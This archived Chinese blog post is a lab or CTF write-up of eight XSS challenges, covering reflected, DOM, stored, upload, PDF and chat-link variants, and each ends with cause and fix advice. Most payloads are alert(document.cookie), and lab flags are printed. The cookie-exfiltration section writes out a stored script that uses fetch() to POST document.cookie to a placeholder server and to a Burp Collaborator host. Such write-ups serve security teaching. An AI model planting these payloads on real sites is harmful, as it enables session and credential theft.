---
title: xss一些实战漏洞
author: Tubby Little Hero
blog_name: Tubby Little Hero
blog_url: https://tubby-little-hero.github.io/
source_url: https://tubby-little-hero.github.io/2026/02/21/xss%E4%B8%80%E4%BA%9B%E5%AE%9E%E6%88%98%E6%BC%8F%E6%B4%9E
published_at: '2026-02-21'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- web渗透
- 实战
summary: xss漏洞
license: 版权归原作者所有
content_hash: sha256:05180b5f868d04cd29f975966ac2d403cd337a5713079856dc16ce9ebc7ff086
---

> **原文标题**：xss一些实战漏洞
> **作者 / 博客**：Tubby Little Hero（[Tubby Little Hero](https://tubby-little-hero.github.io/)）
> **原文链接**：<https://tubby-little-hero.github.io/2026/02/21/xss%E4%B8%80%E4%BA%9B%E5%AE%9E%E6%88%98%E6%BC%8F%E6%B4%9E>
> **发布日期**：2026-02-21 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# DOM XSS in Select

## 进入目标页面

进入目标页面发现只有一个可供用户操作的输入框

怀疑是唯一可能存在的漏洞注入点

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NDk4YWVlOTY0MWM2NzM4YzgxNzM1MzhiNGU2Mzk0YWRfdk5wWUU0Tm9VSWxKaW1JNGpyZXo3QUN3SkJMaEpIMlVfVG9rZW46U04ySWJrNFJIb2taRHZ4Z3h5NGMxUjVTblpmXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 测试

测试是否是可利用的漏洞点

通过切换不同的地区，发现url中有回显

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MGJlMGIxMDNiMmZkNDI1YzI3NDE4MTk4ZGZmMGRkZWVfWGZFalMzd05RdGlxV0JJM1FJYTVqYXNtRDNNOUgwOXJfVG9rZW46RklaemJybURDb2ROT3J4ZDFYM2N1UWRvbkZwXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 构造payload

在url里添加payload

```javascript
<script>alert(document.cookie)</script>
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZTdiNmVhMTExNDE2ZjYyZjJkNTA4MDMwYmY5YmJmZTJfSHRzdHMwVERoa1pzQ0VuUzZHR2Vyb3pnaUc1R3JqVzZfVG9rZW46WGozcmJKanJOb255MmV4ZG52Y2NUeFRQbk1iXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

使用 alert() 语句在页面弹出所需要的 flag。

## 漏洞原因

未对用户的输入做过滤

## 修复建议

对用户输入进行**HTML** **转义**后再插入 DOM（如使用`textContent`代替`innerHTML`）；

限制输入的字符类型（如禁止`<`、`>`、`script`等危险字符 / 关键词）；

使用 CSP（内容安全策略）限制页面可执行的脚本来源。

# Reflected DOM XSS

## 进入目标页面

进入目标页面之后发现一个搜索框可以让用户使用

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ODAzNTM0ODgxYmQyOWNlZWVjNjk4YTU1ZDFhOWYyMjNfamo4S2ZTeXRWWWExcm1JMVNHaG1RaHpnNDhJdklkYnlfVG9rZW46UnVzMWJPNTE0b2RwbGF4YUVJUWNrQUpobmRoXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞分析

首先需要理解 Reflected DOM XSS 的特点：

1.输入（如 URL 参数、搜索框内容）会被前端 JS 直接读取并插入到 DOM 中，但未经过滤 / 转义；

2.攻击代码不会经过后端，而是由浏览器前端直接执行。

从题目提供的页面（TechWire 搜索页）可以看到：搜索框输入内容（如 “qwq”）会被显示在 “Showing results for: qwq” 区域 → 说明搜索输入会被前端直接渲染到页面 DOM 中。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MDkzZDU5Y2Y1MGQ2OTk3YjAwOTI2MTljZGJmYWVlMjlfVGIzWUczMzFuOTJiMVlLNURTNzFNWGYzZ2FrWUhmMzdfVG9rZW46R0tTOWJKcFBwb1ZiaEF4NXY3QmNPbzJHbjVmXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 测试

测试输入是否存在 DOM 注入

在搜索框输入特殊字符（如`<script>alert(1)</script>`），观察页面是否执行 JS。

操作：在搜索框输入：

```javascript
\"-alert('xss')})//
```

点击 “SEARCH” 后，若页面弹出`xss`弹窗 → 说明输入未被过滤，存在 DOM XSS。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NzdmY2M2YTU3Mzc1ZTVmNTMwNDViZDRkZDMxZGMzMTFfUHVpclJuVEdIQ2dkdFA5WXRtbmxsdlJCN0tobTZCRmtfVG9rZW46WG9IV2JqMGVab3FWeTh4d0doZmNmUExibjVnXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 构造payload

构造 Payload 获取 Flag

题目场景中，Flag 通常会在页面中（如隐藏元素、JS 变量），因此可以构造 Payload 读取页面内容。

常用 Payload（以获取页面 DOM 为例）：

```javascript
\"-alert(document.cookie)})//
```

执行后，弹窗会显示页面 HTML 源码，从中即可找到 Flag`flag{7f3c4d5e-9a0b-1c2d-3e4f-`

`5a6b7c8d9e0f}`。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OTYxNjVkOTg2NGQ3NDc0NDU2OGRmMDY1ZmU2ZjYwNTFfeGpOWkR6TzlvT1hVVmFGMGRKdkxhc3JPTFkyem9YTFNfVG9rZW46R2h1c2JieHIwb0lmeG14dnF5emNEOUhubm9kXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞原因

前端 JS 代码直接将**用户输入（搜索内容）** 作为 HTML 插入到 DOM 中（如用`innerHTML`赋值），未对输入进行**HTML 实体转义**（如`<`转成`<`、`>`转成`>`），导致恶意脚本被执行。

## 修复建议

对用户输入进行**HTML** **转义**后再插入 DOM（如使用`textContent`代替`innerHTML`）；

限制输入的字符类型（如禁止`<`、`>`、`script`等危险字符 / 关键词）；

使用 CSP（内容安全策略）限制页面可执行的脚本来源。

# Stored XSS into onclick event

## 进入目标页面

进入目标页面发现是一个类似博客的页面，有发帖子的功能

并且在下方提示点击作者名发生onclick事件

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OTYwZjMxYjYzZTExNzFjZDIzMjNlMDBmNTg4OTVmN2JfV0JQU2dmME4wZ1R0Nkt2MzZXTE9UekNUNVhwNXBISWlfVG9rZW46VWlMMGJVNFhwb21iQUx4RFRxZWNDbWFJbmJoXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

并且在分析源码发现，输入的网站被拼接在了一个`<href>`标签中

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MWZmMjE3YTZkMGFmZWVkNTNlYTllMTNiMDZlYTFmNzBfcUxkTFhtclUyTUFkR0VORmR2RW54QUh2Q01qS2MySzFfVG9rZW46Tmt2dmJmUWRkb0ltVzd4aUFVUmNGTE1JbmNXXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞分析

**反射型 / 存储型** **XSS** **(****HREF** **属性注入型)**核心触发点：用户输入的`Website(网站)`内容，被后端 / 前端**直接拼接在****`<a>`****标签的****`href`****属性值中**，无任何过滤 / 转义，属于典型的`HTML Attribute XSS`

标签的 href 属性的特性：它的取值不仅可以是[http://xxx、https://xxx](http://xxx、https//xxx) 这类合法网址，还支持 JavaScript 伪协议 语法。浏览器解析规则：当 href=”javascript:JS代码” 时，点击这个超链接，浏览器会直接执行 : 后面的所有 JavaScript 代码，这就是本次 XSS 的核心利用原理。

并且本网站没有做任何过滤

## 测试

页面内有三个输入框，分别是 `Author(作者名)`、`Website(网站)`、`Comments(评论)`

`Author` 和 `Comments` 填写**任意内容**即可（例如：test、123、xss 均可），这两个输入框无漏洞，仅为表单提交必填项；

**漏洞利用核心输入框：Website** → 这是唯一需要填写 Payload 的位置。

```javascript
javascript:alert(1)
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NjMxMzI3ZWRlNDBiZDRhOGMzYjVhZDcwMTkxOGM2YzNfQVptSmJKdlducmNaSG9PRFFMWDFiWDVlT1hFcDAyNmFfVG9rZW46SUgyWWI5WmZwb1d0R254NHJ5ZWMyaHUwbndmXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

然后点击帖子的作者名即可发生跳转

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MmNiNTQzMWJkYmIwNDlkYzZmOThlMzViMTk4YzY1N2FfdllGZlUyMVFUd2gxTFVRMlp5OUQyNzBtS29PaUE3bklfVG9rZW46RkRGN2JXbVVEb2ZkekJ4WXJsTmM5aTJUbmxiXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 构造payload

适同样适配`<a href="">`标签的 payload：

```javascript
javascript:alert(document.cookie)
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=Y2JhZTk0YjQyOWQ2ODVjYWI0MDMzODlkZmUwZjU1MDFfdUhtWkExRk40bGFFM3dxeHl2NjhLeEJhQWtyZzdLTTZfVG9rZW46THB4WGJRYnFvb1NVY0h4SXBOWWN0dEx5bm5iXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

即可反射出所需要的`flag(2a31fe22-ef3c-4647-a0ec-d996ce0a1387)`

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YWZjNzk3MDMwZWYwNjMyZmJmZGRmZDAyMDJlOTdlNDNfWXVkWERCNmUyQzZxeEY1YkdHeGZ2RHhJeDBrano0dG5fVG9rZW46TUxMT2JFYWhGb0lxTU14UkloOGNHT2NjblFjXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞原因

开发人员仅将`Website`输入框当作「网址输入项」，默认认为用户只会填写合法的 http/https 网址，未做任何输入校验；

对用户输入的内容，**未做任何字符过滤和 HTML 实体转义**，直接将原始输入内容拼接进 HTML 标签的属性中；

未限制`<a>`标签 href 属性的协议类型，允许执行 javascript 伪协议代码。

## 修复建议

1. **严格校验输入内容的格式**：针对 Website 输入框，只允许填写以`http://`或`https://`开头的合法网址，过滤掉所有以`javascript:`开头的内容；
2. **对用户输入做 HTML 实体转义**：将输入中的特殊字符进行转义，例如：`>`转`>`、`<`转`<`、`:`转`:`，转义后即使输入`javascript:`也会被当作普通文本，无法执行；
3. **限制 href 的合法协议**：后端统一校验，仅放行 `http、https、ftp` 等合法协议，拒绝所有伪协议（javascript/vbscript 等）；
4. 优先使用 `textContent` 赋值，而非直接拼接 HTML 标签属性。

# Cookie Exfiltration

## 进入目标页面

进入目标页面，分析也是一个类似博客的页面，但是有一个受害者标识

结合题目名称可以考虑窃取cookie的xss

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZmE3YzNhNTUwOGQxMGU4MzFjM2RkMDA0OTRiYTQyYjdfclllMEw5UEw0d2VmMVlCdTVkY29IREVsYnZaREozSTRfVG9rZW46SGtwNmI1YjRqb2MxekN4cndVV2NUdFRIbkhlXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞分析

**存储型 XSS + Cookie 窃取**核心目标：通过 XSS 漏洞执行恶意代码，窃取目标用户（如管理员）的 Cookie 信息，最终获取 Flag。

## 测试

**步骤 1：确认 XSS 注入点**

测试评论输入框是否存在存储型 XSS：在`Comment`框输入基础 Payload：

```
<script>alert(1)</script>
```

提交评论后，若页面显示评论时弹出`1` → 确认评论框是存储型 XSS 注入点。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NzA4NDc1MDUwY2UzNDljZDAzOWFmZWEwZTY5OTNiNGRfUG92SmY2RUhLQ3RPc202cUNyb1g0cFBYWVJWbUtwbHRfVG9rZW46Qk03Q2J5NVhWb0J4SXB4MWVvaWM4d3k4blZjXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YjFiOTcyYjliODRhM2M2NTI4ZDhlN2U5OWVmM2QxMDNfc09VazlwbllMNWtxVzVZYkNWdk0xTDNMeXRobUoyT2pfVG9rZW46V0pMc2JZQlh4bzZiYld4cXQyR2NPVzJvbmNlXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

**步骤 2：构造 Cookie 窃取 Payload**

核心思路：利用`script`标签向**自己的服务器 / 接收平台**发送受害者的 Cookie。常用 Payload（需替换`[你的接收地址]`为实际可接收请求的地址，如`https://your-server.com/steal?cookie=`）：

```xml
<script>
fetch('https://[你的接受地址]', {
method: 'POST',
mode: 'no-cors',
body:document.cookie
});
</script>
```

## 构造payload

**提交 Payload 并触发受害者访问**

1. 在`Author`填任意内容（如`test`），`Comment`填上述窃取 Payload；
2. 点击`Post Comment`提交评论；
3. 点击页面右上角`Open Victim Viewer` → 模拟受害者（如管理员）访问该页面，此时评论中的 Payload 会被执行，受害者的 Cookie 会发送到你的接收地址。
4. 接收地址通过bp的Collaborator来实现

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OGNkNDYyYTY4YmFhY2Y0Y2VjYjJjMmE5YjNkNjhmNDFfekdqbjdhQVloWnFCN0pIYWdDY0NiZHowV084UXl2Rk1fVG9rZW46TGFYZWJxVkRqb0Z2dnd4elNnNWMzZDhIblVmXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

1. 点击”开始“之后复制payload的地址

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YWI2YjM4ZjA2ZTYzNWJmYzlhOTJlOWMwZTZkYjVmYzVfRjVkeTZuT3N2azQ4RlFpUHFKdTF1UkI1ZHA0dlpwQVhfVG9rZW46SW4zUmJqUTlMb1F5dHJ4VWZEcGNUUHMzbkFlXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

1. 构造完整payload

```xml
<script>
fetch('https://659e4s5ridhvlpu6dypgmh19q0wrki87.oastify.com]', {
method: 'POST',
mode: 'no-cors',
body:document.cookie
});
</script>
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=M2FhMjYzZDA1ZmIxNjljNTU3YWQwMGNjMjhlZjI1ODhfQ1gxUVVPbFg3WU9KazRxN3R6cTFteWJRY0FheTBWdndfVG9rZW46TDgzZWJSYWNhb3lDZHl4YUhyRmNlTW0zblVnXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

1. 触发之后在bp里面看交互结果，只需要关注类型是 HTTP 协议的记录 发现可以得到一些session和对应的flag，只要我们能得到管理员的 session 就可以拿到需要的flag

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NTE0YzgwZTVjYTM3MWQ2NTIwMTU2NWJhMjA5ZWQxODdfSzJSS1hIU28wQ1M1TDhvWkhnMG1QdFFWUjR1MTBCZlZfVG9rZW46THI0R2J0d3Vjb1B3SGl4bGRUQ2NRNzIzblBnXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

1. 最后得到需要的flag

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MmI5MWM1NjEyMWY1ODQ0N2M1MGJjYjVkMDc4NTI3YmNfcU1FeHowU3BXRkNxUndQZDRJRjg2S24xbnIzRmRscU1fVG9rZW46Q0Eya2JzOUhJb1o0bm94cnZrZGNpUkl3bkRkXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞分析

评论系统未对用户输入的内容做**XSS 过滤 / 转义**，导致恶意脚本被存储并执行；

未对 Cookie 设置`HttpOnly`属性 → Cookie 可被前端 JS 读取（若设置`HttpOnly`，`document.cookie`无法获取该 Cookie）。

## 修复建议

对用户输入的评论内容做**HTML 实体转义**（如`<`转`<`、`>`转`>`）；

为敏感 Cookie 设置`HttpOnly`属性，禁止前端 JS 读取；

启用 CSP（内容安全策略），限制页面可加载的脚本来源。

# Upload Path URl XSS

## 进入目标页面

进入目标页面，发现有一个文件上传的功能点

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MjM4MjcwNzY1NDE1ZjVmMDQ1M2QxYzA2YjhmZDY5ZDJfUUZHVkJ6aG1LSVlNZGtpU0h0cXFZNWxENzFtQlVoWkZfVG9rZW46SDZzbWI1dFNPb29ySm14V3UyMGNlZm5TbmpiXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞分析

**存储型 XSS（上传路径 URI 注入型）**核心触发点：上传的`.html`文件会被存储到服务器，其访问路径（URI）/ 文件内容会被页面渲染，从而触发 XSS。

页面是`Upload & Download`系统，规则：

- 仅允许上传`.html`后缀的文件；
- 文件上传后会被**随机重命名**，但内容会被保留。

## 测试

**构造恶意****`.html`****文件**

创建一个本地`.html`文件（如`xss.html`），写入 XSS 代码（基础弹窗验证）：

```html
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"> <meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Document</title>
<script>alert(1)</script>
</head>
<body>
</body>
 </html>
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=Nzg0YmYxYjk1N2YxZmMyZDBiMGVjMmJmZjNiNGQ4YjhfS0FHZjFCZndKbHdYZEtxNlN4d3dZTDk3Ylh4QmRjb2RfVG9rZW46QWVpQ2JnRGl3b0VjYmF4cVZmNGN4U3NLbkZnXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

然后将它上传到上传文件部分

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NjA5MWNjYzRkZTc0Y2RjYTk1OTAwYzk5MTU3N2RkOTFfbTc1dDRJbHUwMWlqWDZGVWtKWElMWEZ0ekhRYW9qWlRfVG9rZW46S2c4N2JPZElGbzdVRVl4c2ViVGNjSzdqbkVkXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

接着点击 view 查看就可以执行其中的xss恶意代码

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OTJlZDk2MDA3MDNhODkzOTY3YjBiOWFjOWQwYTI3NWVfT2RSSE80RVdKMkk2cVpPS0RkbE81WVFXUzg2WU5LenlfVG9rZW46WGZQd2I5WkZ5b0VTVFF4MmRMYmNRWFppbm9qXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 构造payload

要获取 Flag，可将文件内容替换为窃取代码（如读取页面 / Cookie）：

```html
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"> <meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Document</title>
<script>alert(document.cookie)</script>
</head>
<body>
</body>
 </html>
```

上传后访问文件，弹窗内容中即可提取flag`(B078676ab-9384-4248-ba02-95ed3c93c791)`格式的 Flag。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=M2MzMWRmYjEzNTMxMjQ5ZjkxNGZmMjQ3NGI2ZDY1ODRfdUhlZjJ2Zmltd3FBd0ZyRzBTZFZnOEdCbktROXZ5Nk1fVG9rZW46UGJDeWJMUjRMbzhsMmh4cFE2NmM4aHYybjdjXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞原因

系统允许上传`.html`文件，且未对文件内容做**XSS 过滤**；

上传后的`.html`文件可直接通过 URI 访问，浏览器会解析并执行其中的脚本代码。

## 修复建议

限制上传文件的类型（避免允许`.html`/`.js`等可执行脚本的后缀）；

对上传的文件内容进行**恶意代码扫描 / 过滤**；

上传文件存储到非 Web 可访问目录，或通过后端中转下载（避免直接访问文件 URI）

# Hidden Adurl Reflected XSS

## 进入目标页面

进入目标页面，发现页面是一个工单状态

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YzdjYzg2NzYxNWVlYjUxNjhkMDJkNTRhMDk4NTJkYzZfTTBWZjg5T3hxVWx5MzhrTWxVS3FFaGdVOTZzYkdwQjJfVG9rZW46UXZXU2JlcHc0b281bTF4bXEyNWMxU3NGbjFjXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞分析

**反射型 XSS（隐藏 URL 参数注入型）**核心触发点：页面存在**隐藏的 URL 参数**（如`adurl`），参数值被直接渲染到页面 DOM 中，未做过滤 / 转义，从而触发反射型 XSS。

页面是 “客服中心・工单状态” 系统，包含 “合作方” 信息和 “立即参与” 按钮。结合题目名 “Hidden Adurl”，推测页面会读取**URL 中隐藏的****`adurl`****参数**，并将其值拼接在 “立即参与” 按钮对应的跳转链接（或页面元素）中。

## 测试

点击”立即参与“按钮，跳转到可能含有`adurl` 参数的页面中，发现有一个`adid`的参数在 url 中，并且可以改变

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MGRmYzYxMWU2MjVhZGYxNTExNzEyNTY0N2Y2ZDRjYzJfd2VnZjhBUUdBMUc1c2VkVktteTFXa25ZaG1MazNQUEtfVG9rZW46SlF3RGJLcmlVb3ozamF4NGhDWWMzWU52blpiXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

尝试更改 url 中`adid`的参数值，观察到广告编号改变，可能存在注入点

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=M2JlN2E5OGE2ZDBmZDIyODdmYWI1M2Y3NDhmNmY1MjBfTEx4ak1FWGVVNkdIbW5RNHVtNEpLWWU2N2ZBaVhyQmhfVG9rZW46U3FpYWI5QjQ2b0I2RjF4NzVWNmNkNEdIbmdnXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

尝试构造一个简单的 xsspayload，发现可以成功触发

```html
<script>alert('XSS')</script>
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YzQ1N2MxOGY2NzdjNzFlOWI0MDBmOTYzNGM0ZTRjNmJfOHYwODVMRTRnZ1FRakpRQ3BQRWVKNjRReGNPUmhzRmlfVG9rZW46WnBXNGJSNWptb1pGTTF4V2c3b2MyOXI0bjRjXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 构造payload

构造正式可以获取flag的payload

```html
<script>alert(document.cookie)</script>
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZmMzNTY3ZTBlODA0NDAxZTAyNjc5YTYyODU1MmJmOGNfR3Rta0tsU2k5N1hLNDRSV2tOZzBYa2EzMmpteTRBeUpfVG9rZW46VWFhR2JScHFXb0hndm14aXl2S2NHOXh3bkxjXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞原因

页面未对 URL 中`adurl`参数的内容做**XSS 过滤 / 转义**；

参数值被直接渲染到页面 DOM 中，导致恶意脚本被执行

## 修复建议

对 URL 参数（如`adurl`）的内容做**HTML 实体转义**后再渲染；

限制参数的合法格式（如仅允许 URL 格式，过滤特殊字符）；

启用 CSP（内容安全策略）限制页面可执行的脚本来源。

# PDF Upload XSS

## 进入目标页面

进入目标页面，发现是一个有上传 PDF 文件功能点的页面

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZTliYjUxNDZkYjc3ZDlmN2VjYTRjYjZjMTA4YWU3M2NfcHBNMlp2eXpBS0FuYzkyS1M3RUhaVndBQWd2SWRlTTZfVG9rZW46TVdlM2JucDNyb1A2QXZ4UVV2QWNpYVdnblRyXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞分析

**存储型 XSS（PDF 文件内容注入型）**核心触发点：系统允许上传 PDF 文件，且上传后的 PDF 会被页面直接渲染 / 预览，若 PDF 中包含恶意脚本代码，可触发 XSS。

页面是 “实验文档中心”，仅允许上传**PDF 格式文件**，上传后会显示在 “历史上传” 列表中。漏洞逻辑：构造包含 XSS 代码的 PDF 文件，上传后访问 / 预览该文件时，浏览器解析 PDF 内容并执行恶意脚本。

## 测试

**骤 1：构造含 XSS 代码的 PDF 文件**

通过工具（如在线 PDF 编辑器、Word 转 PDF）创建 PDF，在文件内容中插入 XSS 脚本：

```
<script>alert('XSS')</script>
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OGE4OWIxODI3NmY0Mjc3ZjRhOWM0MDFlOWZmMTFhY2VfU0RsdWhjdVRKSUtkazVMdG81Uno4UHR1U3dZZEsxcWRfVG9rZW46SmFxbmJwMEZmbzlZbFB4cFZuNWNiUnhQbkhmXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

**步骤 2：上传恶意 PDF 文件**

1. 点击页面 “选择文件”，选中上述构造的恶意 PDF；
2. 点击 “上传” 按钮完成上传；
3. 上传成功后，“历史上传” 列表会显示该 PDF 文件。

**步骤 3：触发 XSS**

点击 “历史上传” 中该 PDF 文件的 “操作”（如预览、打开），浏览器打开 PDF 文件时会解析并执行其中的`<script>`代码 → 弹出`PDF Upload XSS`弹窗，验证漏洞存在。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=N2E3ZDhjYzc4NGVkOTBmYjZkZTZmZWEzZmZkNTYxMmRfbk55c2ZJOFNjY2U5QVlRZmxWNjhmbjNMU0xBb0VwWGNfVG9rZW46R3FycWJVTTJob1BqZm94SGtXMGNDTnpxbllmXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=Y2Y3MWQ2NWMyYzRjNDdiODBlM2E4NjdhN2Y5NGE5YmRfQlVYbEE5VGo0U3JWc1JMR3JyTFpOanhuYXBnS0ZhRTZfVG9rZW46RlVlb2J4ejA4b09hdFZ4Mk43MmN0OVhBbldiXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 构造payload

构造可以获取flag的payload

```html
<script>alert(document.cookie)</script>
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YjFlZTY1OWQ3YzUwNGJmZmEzYTBjODNlMzJhMDgzNDZfWmh4YWk0YVpHMmE5aUg2cXcxMGNYeFNCanczQjRBTWJfVG9rZW46UlhacWJNWVhPb0Q0b3p4NUZpWWNVMU9tbnVkXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞原因

系统未对上传的 PDF 文件内容做**恶意代码扫描 / 过滤**；

上传后的 PDF 文件可直接被浏览器解析，且浏览器支持在 PDF 中执行 JS 脚本。

## 修复建议

限制上传文件的内容类型，禁止 PDF 中包含可执行脚本；

对上传的 PDF 文件进行**内容净化**，移除 HTML/JS 代码；

上传文件存储到非 Web 可访问目录，或通过后端中转预览（避免直接在浏览器中打开）

# Chat Agent link XSS

## 进入目标页面

进入目标页面，发现一个和ai交互的问答框

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MDY4ZWQxMzQ2OGI4MzFhZTdhNDdhOWZlNDM4MDU5MzZfU1lzeUtVMFdMUldwUmlUa0N3ZU1wQ2VKTnlhMTlRN1JfVG9rZW46TzliemJGdEczb0RIN1B4bWx6TGNQWElubkpkXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 漏洞分析

**存储型 XSS（客服聊天链接注入型）**核心触发点：在线客服聊天框的输入内容会被**转发给人工客服查看**，且输入中的链接会被渲染为可点击的超链接；若输入恶意脚本链接，人工客服点击后会触发 XSS。

页面是 “在线客服・智能助手” 系统，包含聊天输入框，且提示 “消息中的链接可被点击”“人工客服会查看原始消息内容”。漏洞逻辑：在聊天框输入含恶意脚本的链接，人工客服点击该链接时执行脚本，从而窃取其 Cookie / 获取 Flag。

## 测试

**构造恶意链接 Payload**

利用`<a>`标签 +`javascript`伪协议构造 Payload（人工客服点击链接时执行脚本）：

```javascript
<script>alert(1)</script>
```

**步骤 2：在聊天框提交 Payload**

1. 在输入框中填入上述恶意链接；
2. 点击 “发送” 按钮提交消息；
3. 点击右侧 “转人工” 按钮，将消息转发给人工客服。

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YWQ2MGEzNWI5OTUxOWU3NDRjZTNmNTNkM2ZiNWViOWRfQU84bUlGSzZOUE9sMDN6ZTNQdk5BR24yN1NSQ1RndzRfVG9rZW46U1BOa2JCc2NRb1dsaDZ4U1BEcWNuUGhWbk9oXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NzM0NmFjM2Y5YmUxODYzNzgwM2Y1MmRhM2QxNWY4MWRfdWpmR3F2UW1tZTY2NERhNkl1b0IxdWZlR0pBSmZJWXNfVG9rZW46TjJrS2JEd1M1b2FJRXB4VVRMZmMwdFl4blJlXzE3NzM5MTUzMjU6MTc3MzkxODkyNV9WNA)

## 构造payload

**触发 XSS（模拟人工客服操作）**

人工客服查看消息时，会点击该 “点击查看详情” 链接 → 执行`javascript`伪协议中的脚本，弹出`Chat Agent XSS`弹窗，验证漏洞存在。

**步骤 4：获取 Flag**

将 Payload 替换为读取 Cookie / 页面内容的代码：

```javascript
<script>alert(document.cookie)</script>
```

人工客服点击后，弹窗会显示其 Cookie 信息，从中提取`flag{xxx}`格式的 Flag。

